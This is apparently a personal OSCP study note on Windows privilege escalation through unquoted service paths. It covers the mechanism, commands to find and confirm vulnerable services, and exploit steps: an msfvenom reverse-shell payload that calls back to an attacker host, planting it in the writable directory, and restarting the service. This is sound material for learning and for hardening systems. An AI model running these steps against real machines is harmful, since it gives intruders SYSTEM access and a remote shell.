---
tags: [oscp, privesc, windows, services, unquoted-path]
aliases: [Unquoted Service Path]
---

# :LiSignpost: Unquoted Service Path

Back to [[00 - Service Misconfigs Index]]

A service whose `BINARY_PATH_NAME` contains **spaces** and is **not quoted** makes Windows try each space-split prefix as an executable. If you can write a malicious exe to an earlier prefix, it runs as the service account (SYSTEM).

## :LiBrain: Why it works
Path: `C:\Program Files\Some App\service.exe` (unquoted). Windows tries, in order:
```
C:\Program.exe

C:\Program Files\Some.exe

C:\Program Files\Some App\service.exe
```
Drop `Some.exe` in `C:\Program Files\` (if writable) → it launches first.

## :LiSearch: Detect
```cmd
wmic service get name,displayname,pathname,startmode | findstr /i "auto" | findstr /i /v "c:\windows\\" | findstr /i /v """
```
Reads as: auto-start services, not in `C:\Windows`, whose path has **no quotes**.

PowerShell / PowerUp:
```powershell
:: from PowerUp, lists candidates
Get-UnquotedService
```

## :LiFlaskConical: Find a writable prefix directory (the real requirement)
An unquoted path is only exploitable if you can **write** to one of the split directories.
```cmd
accesschk.exe /accepteula -uwdq "C:\"

accesschk.exe /accepteula -uwdq "C:\Program Files\"

accesschk.exe /accepteula -uwdq "C:\Program Files\Some App\"

:: or
icacls "C:\Program Files\Some App"
```
Look for write (`W`/`M`/`F`) for your user, `Users`, `Authenticated Users`, or `Everyone`.

> [!warning] Usually `C:\` and `C:\Program Files` are NOT writable by low-priv users. The exploitable case is typically a vendor app installed under a **custom, loosely-permissioned folder**. No writable prefix = not exploitable; move on.

## :LiListOrdered: Exploit
### 1. Build a payload named to match the split
```bash
:: On Kali — name it after the first word before the space in the writable dir
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<KALI> LPORT=443 -f exe -o Some.exe

:: or a simple add-admin exe, or copy nc wrapper
```
### 2. Place it at the writable prefix
```cmd
copy Some.exe "C:\Program Files\Some.exe"

:: for  C:\Program Files\Some App\service.exe  →  prefix exe is "C:\Program Files\Some.exe"
```
### 3. Restart the service (or reboot)
```cmd
sc stop <service> & sc start <service>

:: or wait for reboot if auto-start and you can't restart
```
Catch your shell / use the added admin.

## :LiTriangleAlert: Common errors & fixes

> [!bug] Found unquoted path but can't write to any prefix dir
> Not exploitable this way. Check [[Weak Service Permissions]] (can you just reconfigure it?) or [[Weak Service Binary and Registry Perms]].

> [!bug] Service won't restart / `1053`
> Same as weak-perms: `1053` is normal if your exe isn't a real service — it likely still executed. If it can't be stopped, rely on **reboot** (auto-start services fire at boot).

> [!bug] Wrong exe name — nothing triggers
> Re-derive the name carefully. For `C:\Dev Tools\bin\svc.exe`, the first writable split is `C:\Dev.exe`; inside `C:\Dev Tools\`, it's `C:\Dev Tools\bin.exe`. Match the directory you can actually write to.

> [!bug] Payload runs but as your user, not SYSTEM
> Confirm `SERVICE_START_NAME` is `LocalSystem` (`sc qc <service>`). If it runs as a limited account, you only get that account — still may be useful for lateral creds.

## :LiRefreshCw: Alternatives
[[Weak Service Permissions]] (often easier) · [[Weak Service Binary and Registry Perms]] · [[AlwaysInstallElevated]]

## :LiLibrary: References
- accesschk: `https://learn.microsoft.com/sysinternals/downloads/accesschk`
- msfvenom payload cheatsheet: `https://www.offsec.com/metasploit-unleashed/msfvenom/`
